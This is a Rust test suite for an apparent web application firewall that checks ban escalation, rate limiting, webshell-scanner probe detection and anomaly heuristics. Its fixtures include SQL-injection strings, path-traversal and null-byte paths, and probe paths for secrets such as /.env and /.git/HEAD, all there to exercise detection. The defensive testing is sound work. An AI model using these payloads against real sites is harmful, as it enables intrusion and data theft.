        method: "POST",
        path: "/upload",
        query: None,
        headers: &[("Content-Type", ct)],
        body: Some(&benign_png),
        is_http10: false,
    };
    assert_eq!(inspect_request(&cfg, &png_req), None);

    // Disabling inspect_multipart skips multipart body inspection cleanly.
    let mut no_mp = enabled_waf();
    no_mp.inspect_multipart = false;
    assert_eq!(inspect_request(&no_mp, &sqli_req), None);
}

#[test]
fn ipv6_prefix_ban_len_escalates_native_ipv6_drops_to_cidr_without_affecting_ipv4() {
    use haldir_core::{
        ActorKey, ActorState, CanaryId, CanaryKind, CanaryMatch, CoreEffect, DeploymentMode,
        EnforcementAction, Observation, VirtualTimestamp, evaluate,
    };

    let mut policy = HaldirConfig {
        mode: DeploymentMode::Standalone,
        shadow_mode: false,
        ..HaldirConfig::default()
    };
    policy.enforce.ipv6_prefix_ban_len = Some(64);

    let canary = CanaryMatch {
        canary_id: CanaryId([0xAB; 8]),
        kind: CanaryKind::Route,
        token_hash: [0x11; 32],
        source: "route".to_owned(),
    };

    // Native IPv6 attacker -> DropCidr /64.
    let v6_ip: IpAddr = "2001:db8:abcd:1234::99".parse().expect("v6");
    let v6_state = ActorState::new(ActorKey::Ip(v6_ip));
    let (_, v6_effects) = evaluate(
        v6_state,
        Observation::CanaryTripped(canary.clone()),
        VirtualTimestamp(1_000),
        &policy,
    );
    let v6_cmd = v6_effects.iter().find_map(|e| match e {
        CoreEffect::EnqueueEnforcement(c) => Some(&c.action),
        _ => None,
    });
    assert_eq!(
        v6_cmd,
        Some(&EnforcementAction::DropCidr {
            cidr: "2001:db8:abcd:1234::/64".parse().expect("cidr"),
            ttl_secs: policy.classifier.block_ttl_secs,
        })
    );

    // IPv4-mapped IPv6 attacker -> canonicalized IPv4 DropIp (NOT a /64 CIDR).
    let mapped_ip = IpAddr::V6(Ipv6Addr::new(0, 0, 0, 0, 0, 0xffff, 0xc633, 0x6409));
    let v4_state = ActorState::new(ActorKey::Ip(mapped_ip));
    let (_, v4_effects) = evaluate(
        v4_state,
        Observation::CanaryTripped(canary),
        VirtualTimestamp(1_000),
        &policy,
    );
    let v4_cmd = v4_effects.iter().find_map(|e| match e {
        CoreEffect::EnqueueEnforcement(c) => Some(&c.action),
        _ => None,
    });
    assert_eq!(
        v4_cmd,
        Some(&EnforcementAction::DropIp {
            ip: IpAddr::V4(Ipv4Addr::new(198, 51, 100, 9)),
            ttl_secs: policy.classifier.block_ttl_secs,
        })
    );
}

#[test]
fn ipv6_prefix_ban_len_escalates_native_ipv6_tarpits_to_tarpit_cidr_and_preserves_session_and_ipv4() {
    use haldir_core::{
        ActorKey, ActorState, CanaryId, CanaryKind, CanaryMatch, CoreEffect, DeploymentMode,
        EnforcementAction, Observation, VirtualTimestamp, compute_idempotency_key, evaluate,
    };

    let mut policy = HaldirConfig {
        mode: DeploymentMode::Inline,
        shadow_mode: false,
        nat_safe_inline_blocking: true,
        ..HaldirConfig::default()
    };
    policy.enforce.ipv6_prefix_ban_len = Some(64);

    let sem = CanaryMatch {
        canary_id: CanaryId([0xCD; 8]),
        kind: CanaryKind::SemanticNonce,
        token_hash: [0x22; 32],
        source: "semantic".to_owned(),
    };

    // 1. Direct IP-scoped native IPv6 actor -> TarpitCidr /64.
    let v6_ip: IpAddr = "2001:db8:abcd:1234::99".parse().expect("v6");
    let (_, v6_effects) = evaluate(
        ActorState::new(ActorKey::Ip(v6_ip)),
        Observation::CanaryTripped(sem.clone()),
        VirtualTimestamp(1_000),
        &policy,
    );
    let expected_cidr: ipnet::IpNet = "2001:db8:abcd:1234::/64".parse().expect("cidr");
    let v6_cmd = v6_effects.iter().find_map(|e| match e {
        CoreEffect::EnqueueEnforcement(c) => Some(&c.action),
        _ => None,
    });
    assert_eq!(
        v6_cmd,
        Some(&EnforcementAction::TarpitCidr {
            cidr: expected_cidr,
            ttl_secs: policy.classifier.tarpit_ttl_secs,
        })
    );

    // 2. Session-scoped native IPv6 actor stays Session-scoped on first offense (NAT-safe).
    let sess = ActorKey::Session { ip: v6_ip, fingerprint: [0x55; 16] };
    let (_, sess_effects) = evaluate(
        ActorState::new(sess.clone()),
        Observation::CanaryTripped(sem.clone()),
        VirtualTimestamp(1_000),
        &policy,
    );
    let sess_cmd = sess_effects.iter().find_map(|e| match e {
        CoreEffect::EnqueueEnforcement(c) => Some(&c.action),
        _ => None,
    });
    assert_eq!(
        sess_cmd,
        Some(&EnforcementAction::TarpitIp {
            actor: sess,
            ttl_secs: policy.classifier.tarpit_ttl_secs,
        })
    );

    // 3. IPv4-mapped IPv6 actor stays TarpitIp (never escalated to /64 CIDR).
    let mapped_ip = IpAddr::V6(Ipv6Addr::new(0, 0, 0, 0, 0, 0xffff, 0xc633, 0x6409));
    let (_, v4_effects) = evaluate(
        ActorState::new(ActorKey::Ip(mapped_ip)),
        Observation::CanaryTripped(sem),
        VirtualTimestamp(1_000),
        &policy,
    );
    let v4_cmd = v4_effects.iter().find_map(|e| match e {
        CoreEffect::EnqueueEnforcement(c) => Some(&c.action),
        _ => None,
    });
    assert!(matches!(v4_cmd, Some(EnforcementAction::TarpitIp { .. })));

    // 4. TarpitCidr has a distinct discriminant/idempotency key from DropCidr.
    let drop_key = compute_idempotency_key(
        &EnforcementAction::DropCidr { cidr: expected_cidr, ttl_secs: 300 },
        None,
        1,
    );
    let tarpit_key = compute_idempotency_key(
        &EnforcementAction::TarpitCidr { cidr: expected_cidr, ttl_secs: 300 },
        None,
        1,
    );
    assert_ne!(drop_key, tarpit_key);
}

#[test]
fn clean_static_asset_rate_guard_exemption_and_bypass_defenses() {
    // Clean GET/HEAD static assets (including WordPress/CDN cache-buster queries) -> exempt.
    for (method, path, query) in [
        ("GET", "/wp-content/uploads/2026/04/borsa-1.jpg", None),
        ("HEAD", "/wp-content/uploads/2026/04/photo.WEBP", None),
        ("GET", "/wp-content/themes/store/style.css", Some("ver=11.3.2")),
        ("GET", "/wp-includes/js/jquery/jquery.min.js", Some("?ver=3.7.1")),
        ("GET", "/_next/static/media/font.woff2", Some("v=1745201928&w=800&q=75")),
        ("GET", "/wp-content/uploads/Borsa%20Nera.png", None),
        ("GET", "/assets/logo.svg", Some("")),
        ("GET", "/assets/app.js.map", None),
        ("GET", "/favicon.ico", None),
        // The image services of Next.js, Vercel and Astro. A page of a catalogue asks for dozens.
        ("GET", "/_next/image", Some("url=%2Fprodotti%2Fborsa-1.jpg&w=640&q=75")),
        ("GET", "/_next/image", Some("url=https%3A%2F%2Fcdn.shop.example%2Fa%20b.jpg%3Fv%3D12%26w%3D800&w=3840&q=75&dpl=dpl_9xYz")),
        ("GET", "/_vercel/image", Some("url=/img/borsa.png&w=1080&q=80")),
        ("GET", "/_image", Some("href=%2F_astro%2Fborsa.D3xk.jpg&w=800&h=600&f=webp")),
    ] {
        assert!(
            is_clean_static_asset_request(method, path, query),
            "expected clean static asset exemption for {method} {path} {query:?}"
        );
    }

    // Dynamic routes, writes, PATH_INFO scripts, traversal, and non-cache queries -> NEVER exempt.
    let long_q = format!("ver={}", "a".repeat(65));
    for (method, path, query) in [
        ("POST", "/wp-content/uploads/2026/04/borsa-1.jpg", None),
        ("PUT", "/assets/style.css", None),
        ("DELETE", "/assets/logo.png", None),
        ("GET", "/shop/borse", None),
        ("GET", "/wp-json/wc/v3/products", None),
        ("GET", "/xmlrpc.php", None),
        ("GET", "/wp-login.php/fake.css", None),
        ("GET", "/index.PHP/theme.js", None),
        ("GET", "/api.jsp/x.png", None),
        ("GET", "/wp-content/uploads/shell.php.jpg", None),
        ("GET", "/wp-login.php%2ffake.css", None),
        ("GET", "/wp-content/../wp-login.php", None),
        ("GET", "/wp-content/uploads/../../secret.jpg", None),
        ("GET", "/wp-content/uploads/%2e%2e/x.jpg", None),
        ("GET", "/wp-content/uploads/x%5cy.jpg", None),
        ("GET", "/wp-content/uploads/x\\y.jpg", None),
        ("GET", "/shop?b/x.jpg", None),
        ("GET", "/shop#b/x.jpg", None),
        ("GET", "/shop\0b/x.jpg", None),
        ("GET", "/wp-content/uploads/x%00.jpg", None),
        ("GET", "/.jpg", None),
        ("GET", "relative.jpg", None),
        ("GET", "/wp-content/uploads/a.jpg", Some("q=1'+OR+'1'='1")),
        ("GET", "/wp-content/uploads/a.jpg", Some("a=1&b=2&c=3&d=4")),
        ("GET", "/wp-content/uploads/a.jpg", Some("ver=1&&v=2")),
        ("GET", "/wp-content/uploads/a.css", Some("ver=%27")),
        ("GET", "/wp-content/uploads/a.jpg", Some(long_q.as_str())),
        ("GET", "/_next/image", None),
        ("GET", "/_next/image", Some("w=640&q=75")),
        ("GET", "/_next/image", Some("url=%2Fa.jpg&w=640&q=75&action=login")),
        ("GET", "/_next/image", Some("url=%2Fa.jpg&url=%2Fb.jpg&w=640")),
        ("GET", "/_next/image", Some("url=%2Fa.jpg'or'1&w=640")),
        ("POST", "/_next/image", Some("url=%2Fa.jpg&w=640&q=75")),
        ("GET", "/_next/image/x", Some("url=%2Fa.jpg&w=640&q=75")),
        ("GET", "/_next/data/build/shop.json", Some("url=%2Fa.jpg&w=640&q=75")),
        ("GET", "/shop", Some("url=%2Fa.jpg&w=640&q=75")),
    ] {
        assert!(
            !is_clean_static_asset_request(method, path, query),
            "must NOT exempt {method} {path} {query:?} from AdaptiveRateGuard"
        );
    }
}

#[test]
fn script_probe_guard_catches_random_webshell_scanners_with_zero_fp_on_admins_and_shoppers() {
    let default_cfg = HaldirConfig::default();
    assert_eq!(default_cfg.waf.script_probe_threshold, 6);
    assert_eq!(WafFindingKind::ScriptProbeFlood.as_str(), "script_probe_flood");
    assert_eq!(WafFindingKind::NotFoundProbeFlood.as_str(), "not_found_probe_flood");

    // Validation rejects threshold > 32, accepts 0 (disabled) and 6 (default).
    assert!(HaldirConfig::from_toml("[waf]\nscript_probe_threshold = 0\n").is_ok());
    assert!(HaldirConfig::from_toml("[waf]\nscript_probe_threshold = 32\n").is_ok());
    assert_eq!(
        HaldirConfig::from_toml("[waf]\nscript_probe_threshold = 33\n"),
        Err(ConfigError::InvalidValue {
            field: "waf.script_probe_threshold",
            reason: "must be <= 32",
        })
    );

    // Random non-core PHP/script paths ARE probeable (real prod scanner paths).
    for path in [
        "/po55.php",
        "/pu9.php",
        "/gck.php",
        "/tiakmlo.php",
        "/filefuns.php",
        "/moddofuns.php",
        "/djpiukbf.php",
        "/about.php",
        "/wp-content/plugins/unknown/backdoor.php",
        "/wp-admin/includes/random_shell.php",
        "/api/v1/legacy.jsp",
    ] {
        assert!(
            is_probeable_script_path(path, None),
            "expected probeable script path for {path}"
        );
    }

    // Core CMS scripts, clean storefront routes, static assets, and authenticated /wp-admin/ are EXEMPT.
    for (path, cookie) in [
        ("/index.php", None),
        ("/wp-login.php", None),
        ("/wp-cron.php", None),
        ("/wp-admin/admin-ajax.php", None),
        ("/wp-admin/admin-post.php", None),
        ("/wp-admin/edit.php", None),
        ("/wp-admin/post.php", None),
        ("/wp-admin/index.php", None),
        ("/wp-admin/upload.php", None),
        ("/wp-admin/custom-plugin-tool.php", Some("wordpress_logged_in_abc123=admin")),
        ("/prodotto/borsa-balenciaga/", None),
        ("/wp-json/wc/store/v1/products", None),
        ("/wp-content/themes/xstore/style.css", None),
    ] {
        assert!(
            !is_probeable_script_path(path, cookie),
            "must NOT classify benign path as scanner probe: {path} cookie={cookie:?}"
        );
    }

    // Authenticated WP cookie does NOT exempt non-/wp-admin/ webshell probes!
    assert!(is_probeable_script_path("/po55.php", Some("wordpress_logged_in_fake=1")));

    // Inline 404 probe filter catches high-signal script/backup/config/secret paths, ignores normal slugs/media.
    for p in ["/x.php", "/backup.sql", "/site.zip", "/.env", "/app.bak", "/.git/HEAD", "/secret.yaml"] {
        assert!(is_inline_404_probe_path(p), "expected inline 404 probe path for {p}");
    }
    for p in ["/prodotto/old-item/", "/images/missing.jpg", "/favicon.ico", "/robots.txt", "/blog/404"] {
        assert!(!is_inline_404_probe_path(p), "must NOT track benign 404 slug {p}");
    }

    // ScriptProbeGuard: distinct path hashing, deduplication, threshold=6, canonical IP, window reset, 8192 cap.
    let mut guard = ScriptProbeGuard::new();
    let ip_v4 = IpAddr::V4(Ipv4Addr::new(94, 26, 83, 88));
    let ip_v6_mapped: IpAddr = "::ffff:94.26.83.88".parse().expect("mapped");

    // threshold == 0 is a strict no-op.
    assert!(!guard.check_and_record(ip_v4, script_probe_path_hash("/a.php"), 1_000, 0));
    assert_eq!(guard.tracked_ips(), 0);

    // Repeating the same path (even with different case/query/slashes) counts only ONCE.
    for variant in ["/po55.php", "/PO55.PHP", "//po55.php", "/po55.php?cmd=id", "/po55.php?x=2"] {
        assert!(!guard.check_and_record(ip_v4, script_probe_path_hash(variant), 10_000, 6));
    }

    // 4 more distinct scripts (total 5) stay below threshold=6; 6th (via mapped IPv6) triggers!
    for p in ["/pu9.php", "/gck.php", "/tiakmlo.php", "/filefuns.php"] {
        assert!(!guard.check_and_record(ip_v4, script_probe_path_hash(p), 10_500, 6));
    }
    assert!(guard.check_and_record(ip_v6_mapped, script_probe_path_hash("/moddofuns.php"), 11_000, 6));
    assert_eq!(guard.tracked_ips(), 1);

    // After 120s window expiry, bucket resets cleanly.
    assert!(!guard.check_and_record(ip_v4, script_probe_path_hash("/fresh.php"), 135_000, 6));

    // Bounded capacity cap at MAX_SCRIPT_PROBE_IPS (8192).
    let mut bounded = ScriptProbeGuard::new();
    for idx in 0u32..8_600 {
        let a = ((idx >> 8) & 0xff) as u8;
        let b = (idx & 0xff) as u8;
        let ip = IpAddr::V4(Ipv4Addr::new(198, 51, a, b));
        let _ = bounded.check_and_record(ip, script_probe_path_hash("/rand.php"), 1_000 + u64::from(idx), 6);
        assert!(bounded.tracked_ips() <= MAX_SCRIPT_PROBE_IPS);
    }
    assert_eq!(bounded.tracked_ips(), MAX_SCRIPT_PROBE_IPS);
}

#[test]
fn script_paths_are_told_apart_at_the_edges() {
    // `/uploads0/` is as long as `/wp-admin/`.
    for path in ["/uploads0/admin-ajax.php", "/a.php", "/WP-ADMIN/x/admin-ajax.php"] {
        assert!(is_probeable_script_path(path, None), "{path}");
    }
    assert!(!is_probeable_script_path("/.php", None), "an extension without a name");
    // A WordPress below a directory counts as one place, whichever of its scripts are asked for.
    let blog = script_probe_slot("/blog/wp-login.php", None);
    assert!(blog.is_some());
    for path in ["/BLOG/wp-admin/edit.php", "/blog//wp-admin/index.php?x=1", "/blog/index.php", "/blog/wp-includes/js/tinymce/wp-tinymce.php"] {
        assert_eq!(script_probe_slot(path, None), blog, "{path}");
    }
    let tool = "/blog/wp-admin/network/tool.php";
    assert_eq!(script_probe_slot(tool, Some("wordpress_logged_in_1=x")), blog);
    for (path, cookie) in [(tool, None), ("/shop/wp-login.php", None), ("/blog/a.php", Some("wordpress_logged_in_1=x")), ("/blog/a.php/wp-login.php", None)] {
        let slot = script_probe_slot(path, cookie);
        assert!(slot.is_some() && slot != blog, "{path}");
    }
    let long = format!("{}; WordPress_Logged_In_1=x", "a=b; c=d".repeat(20));
    for (cookie, probeable) in [("session=1", true), ("", true), ("wordpress_logged_in_", false), (long.as_str(), false)] {
        assert_eq!(is_probeable_script_path("/wp-admin/tool.php", Some(cookie)), probeable, "{cookie}");
    }
    for path in ["/.env", "/.HTACCESS", "/.htpasswd", "/a.php", "/a.bak", "/.svn/entries", "/.hg/store"] {
        assert!(is_inline_404_probe_path(path), "{path}");
    }
    for path in ["/env", "/htaccess", "/.bak", "/a.html"] {
        assert!(!is_inline_404_probe_path(path), "{path}");
    }
    // FNV-1a of `/a.php`.
    assert_eq!(script_probe_path_hash("/A.php?x#y"), 0x5397_3579_f327_f36b);
}

#[test]
fn script_probes_are_counted_anew_after_the_window_and_addresses_kept_until_there_are_too_many() {
    let mut guard = ScriptProbeGuard::new();
    let ip = |n: u32| IpAddr::V4(Ipv4Addr::from(0xc612_0000 + n));
    // The third path in one window is the limit; the same paths later start from one again.
    for start_ms in [1_000, 121_000, 241_000] {
        let hits = [1, 2, 3].map(|hash| guard.check_and_record(ip(0), hash, start_ms, 3));
        assert_eq!(hits, [false, false, true], "{start_ms}");
    }
    guard.check_and_record(ip(1), 1, 900_000, 3);
    assert_eq!(guard.tracked_ips(), 2, "nothing is dropped while there is room");

    // Full: those whose window is over go first, and then the one that came first.
    for n in 2..8_192 {
        guard.check_and_record(ip(n), 1, 900_000 + u64::from(n), 3);
    }
    assert_eq!(guard.tracked_ips(), 8_192);
    guard.check_and_record(ip(9_000), 1, 910_000, 3);
    assert_eq!(guard.tracked_ips(), 8_192, "the address from the first windows made room");
    guard.check_and_record(ip(9_001), 1, 910_000, 3);
    guard.check_and_record(ip(1), 2, 910_000, 3);
    assert!(!guard.check_and_record(ip(1), 3, 910_000, 3), "the oldest was forgotten, so this is its second path");
    guard.check_and_record(ip(8_191), 2, 910_000, 3);
    assert!(guard.check_and_record(ip(8_191), 3, 910_000, 3), "a recent one was not");
}

/// Many people behind one address can reach these without an attack.
#[test]
fn only_the_two_volume_limits_never_count_as_an_offence() {
    use WafFindingKind::{AdaptiveRateLimit, LoginBruteForce, NotFoundProbeFlood, ScriptProbeFlood, SyntacticShell, SyntacticSqli};
    for (kind, volume) in [
        (AdaptiveRateLimit, true), (LoginBruteForce, true), (SyntacticSqli, false), (SyntacticShell, false),
        (ScriptProbeFlood, false), (NotFoundProbeFlood, false),
    ] {
        assert_eq!(kind.is_volume_limit(), volume, "{kind:?}");
    }
}

/// Real browsers send a language with every page, so each contradiction alone is no proof.
#[test]
fn a_browser_is_called_forged_only_when_several_signs_agree() {
    let chrome = ("User-Agent", "Mozilla/5.0 Chrome/131.0.0.0 Safari/537.36");
    let (html, host, second_host) = (("Accept", "text/html"), ("Host", "shop.example.it"), ("Host", "b.example"));
    let (lang, no_lang) = (("Accept-Language", "it"), ("Accept-Language", " "));
    let forged = |headers: &[(&str, &str)]| {
        detect_protocol_anomaly(&get_req("/", None, headers)).map(|f| f.fingerprint) == Some("proto:spoofed_chrome_headers")
    };
    assert!(forged(&[chrome, html, host, second_host]));
    assert!(forged(&[chrome, html, no_lang, host, second_host]));
    assert!(forged(&[chrome, html, ("Host", "")]));
    assert!(forged(&[chrome, html, ("Host", "a b")]));
    assert!(forged(&[chrome, html, host, ("X-Note", "a\u{1}b")]));
    assert!(forged(&[chrome, html, host, ("X-Note", "a\u{7f}b")]));
    assert!(!forged(&[chrome, html, host, ("X-Note", "a\tb")]), "a tab is allowed");
    assert!(!forged(&[chrome, html, host]));
    assert!(!forged(&[chrome, html, lang, host, second_host]));
    assert!(!forged(&[chrome, host, second_host]));
    assert!(!forged(&[html, host, second_host]));
}

#[test]
fn only_a_current_browser_cannot_speak_http_1_0() {
    for (agent, impossible) in [
        ("Chrome/131.0", true), ("Mozilla/5.0 Firefox/115.0", true), ("Chrome/99.0.1", false), ("Chrome/1a1", false),
        ("Chrome/011", false), ("Chrome/13", false), ("curl/8.10.1", false),
    ] {
        let headers = [("User-Agent", agent)];
        let request = WafRequestView { is_http10: true, ..get_req("/", None, &headers) };
        assert_eq!(detect_protocol_anomaly(&request).is_some(), impossible, "{agent}");
    }
}

#[test]
fn lists_may_repeat_a_parameter_and_single_values_may_not() {
    for (name, conflict) in [("id", true), ("id[]", false), ("id%5B%5D", false), ("id%5b%5d", false), ("id%5B", true)] {
        let query = (0..5).map(|i| format!("{name}={i}")).collect::<Vec<_>>().join("&");
        assert_eq!(detect_protocol_anomaly(&get_req("/", Some(&query), &[])).is_some(), conflict, "{name}");
    }
}

#[test]
fn a_full_rate_guard_drops_nobody_for_an_address_it_knows() {
    let mut guard = AdaptiveRateGuard::new();
    let ip = |n: u32| IpAddr::V4(Ipv4Addr::from(0xc612_0000 + n));
    for n in 0..8_192 {
        guard.check_and_record(ip(n), 1_000, 100);
    }
    guard.check_and_record(ip(5), 1_000, 100);
    assert_eq!(guard.tracked_ips(), 8_192);
}

#[test]
fn query_limits_hold_to_the_last_allowed_one() {
    let params = |n: usize| (0..n).map(|i| format!("p{i}={i}")).collect::<Vec<_>>().join("&");
    let finding = |query: &str| detect_protocol_anomaly(&get_req("/", Some(query), &[])).map(|f| f.fingerprint);
    assert_eq!(finding(&params(64)), None);
    assert_eq!(finding(&params(65)), Some("proto:hpp_param_flood"));
    let version = |bytes: usize| format!("v={}", "a".repeat(bytes - 2));
    assert!(is_clean_static_asset_request("GET", "/a.css", Some(&version(64))));
    assert!(!is_clean_static_asset_request("GET", "/a.css", Some(&version(65))));
}

#[test]
fn a_clock_that_is_set_back_does_not_stretch_the_windows() {
    let ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 7));
    let mut rate = AdaptiveRateGuard::new();
    assert!(!rate.check_and_record(ip, 7_200_000, 120));
    // One hour back, then three requests a minute for almost an hour.
    for n in 0..177 {
        assert!(!rate.check_and_record(ip, 3_600_000 + n * 20_000, 120), "request {n}");
    }

    let mut probes = ScriptProbeGuard::new();
    assert!(!probes.check_and_record(ip, 1, 7_200_000, 6));
    // One new script every ten minutes.
    for n in 0..5 {
        assert!(!probes.check_and_record(ip, 2 + n, 3_600_000 + n * 600_000, 6), "script {n}");
    }
}

/// The clock is also corrected by less than a window, and then the visitor is still active.
#[test]
fn a_small_step_back_of_the_clock_keeps_visitors_and_scanners_apart() {
    let ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 8));
    for step_back_ms in [2_000, 45_000, 90_000, 119_000, 150_000] {
        let start = 7_200_000_u64;
        // Half the limit, with the clock set back after 50 seconds.
        let mut rate = AdaptiveRateGuard::new();
        for n in 0..300_u64 {
            let elapsed = n * 1_000;
            let now = if elapsed < 50_000 { start + elapsed } else { start + elapsed - step_back_ms };
            assert!(!rate.check_and_record(ip, now, 120), "request {n}, {step_back_ms} ms back");
        }
        // Whoever sends ten times as much is over the limit within a minute after the step.
        let after = start - step_back_ms;
        assert!((0..600_u64).any(|n| rate.check_and_record(ip, after + n * 75, 120)), "{step_back_ms} ms back");

        let mut probes = ScriptProbeGuard::new();
        assert!(!probes.check_and_record(ip, 0, start, 6));
        for n in 1..6_u64 {
            assert!(!probes.check_and_record(ip, n, start - step_back_ms + n * 121_000, 6), "script {n}");
        }
        let mut probes = ScriptProbeGuard::new();
        assert!(!probes.check_and_record(ip, 0, start, 6));
        let found = (1..=6_u64).any(|n| probes.check_and_record(ip, n, start - step_back_ms + n, 6));
        assert!(found, "{step_back_ms} ms back");
    }
}

/// Parallel requests read the clock before they are counted, so they can arrive out of order.
#[test]
fn requests_that_overtake_each_other_do_not_clear_a_counter() {
    let ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 9));
    let mut rate = AdaptiveRateGuard::new();
    let over = (0..=120_u64).filter(|n| rate.check_and_record(ip, 7_200_000 - (n % 7) * 100, 120)).count();
    assert_eq!(over, 1, "the 121st request");
    let mut probes = ScriptProbeGuard::new();
    let found = (0..6_u64).filter(|&n| probes.check_and_record(ip, n, 7_200_000 - (n % 3) * 400, 6)).count();
    assert_eq!(found, 1, "the sixth script");
}

/// Addresses that were counted under the wrong clock make room for those that come after it.
#[test]
fn a_full_table_drops_buckets_from_the_future_first() {
    let address = |n: usize| IpAddr::from(u32::try_from(0x0A00_0000 + n).unwrap().to_be_bytes());
    let visitor = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 10));
    let mut rate = AdaptiveRateGuard::new();
    for n in 0..MAX_RATE_TRACKED_IPS - 1 {
        rate.check_and_record(address(n), 7_200_000, 120);
    }
    // One hour back: a flood over the limit is counted although new addresses keep coming.
    let mut over = 0;
    for n in 0..200 {
        let now = 3_600_000 + n as u64;
        over += usize::from(rate.check_and_record(visitor, now, 120));
        rate.check_and_record(address(1_000_000 + n), now, 120);
    }
    assert_eq!(over, 80);
    assert!(rate.tracked_ips() <= MAX_RATE_TRACKED_IPS);
}

/// The queries are real ones: shoppers tick several sizes, readers several formats.
#[test]
fn several_choices_of_a_filter_are_no_parameter_pollution() {
    let finding = |query: &str| detect_protocol_anomaly(&get_req("/", Some(query), &[])).map(|f| f.fingerprint);
    for query in [
        "navsrc=subSale&size=XXL&size=1X&size=2X&size=3X&size=4X&size=Bottoms_XXL&size=Bottoms_1X&filters=size",
        "Collection=Midnight&Collection=Scarlet&Collection=Metropolitan&Collection=Scarlet%20Dream&Collection=Victorian%20Collection",
        "brand=Levi%27s&brand=C%26A&brand=H%26M&brand=Kids%20(0-2)&brand=Marc%20O%27Polo",
        "documentos=139&documentos=138&documentos=141&documentos=137&documentos=136",
        "accept=*%2F*&accept=a&accept=b&accept=c&accept=d",
    ] {
        assert_eq!(finding(query), None, "{query}");
    }
    // Some servers join the copies with a comma, which the comments then hide.
    for query in [
        "name=1&name=/*&name=*/union/*&name=*/select/*&name=*/1",
        "name=1&name=%2F%2A&name=%2a%2funion%2f%2A&name=*%2Fselect/%2a&name=%2A/1",
        "ID=1&ID=2&ID=3&ID=4&ID=5",
    ] {
        assert!(detect_protocol_anomaly(&get_req("/", Some(query), &[])).is_some(), "{query}");
    }
}

/// WordPress saves a menu with eleven fields for each entry.
#[test]
fn the_fields_of_lists_do_not_count_as_a_flood() {
    let cfg = enabled_waf();
    let fields = |name: &str| (0..200).map(|i| name.replace('#', &i.to_string()) + "=1").collect::<Vec<_>>().join("&");
    let form = |body: &str| {
        let headers = [("Content-Type", "application/x-www-form-urlencoded")];
        let req = WafRequestView { method: "POST", path: "/wp-admin/nav-menus.php", query: None, headers: &headers, body: Some(body.as_bytes()), is_http10: false };
        inspect_request(&cfg, &req).map(|f| f.fingerprint)
    };
    for (name, is_flood) in [("menu-item-title[#]", false), ("menu-item-title%5B#%5D", false), ("data[#][name]", false), ("p#", true), ("p[#", true), ("p#]", true)] {
        let fields = fields(name);
        // A form has a higher limit: `p#` is also how a cart or a survey numbers its fields.
        assert_eq!(form(&fields), None, "{name}");
        assert_eq!(form(&format!("{fields}&{}", fields.replace('p', "q"))), is_flood.then_some("proto:hpp_form_flood"), "{name}");
        let query = inspect_request(&cfg, &get_req("/", Some(&fields), &[])).map(|f| f.fingerprint);
        assert_eq!(query, is_flood.then_some("proto:hpp_param_flood"), "{name}");
    }
    // They are read all the same.
    assert_eq!(form(&format!("{}&data[201]=1'+or+'1'='1", fields("data[#]"))), Some("sqli:boolean_tautology"));
}
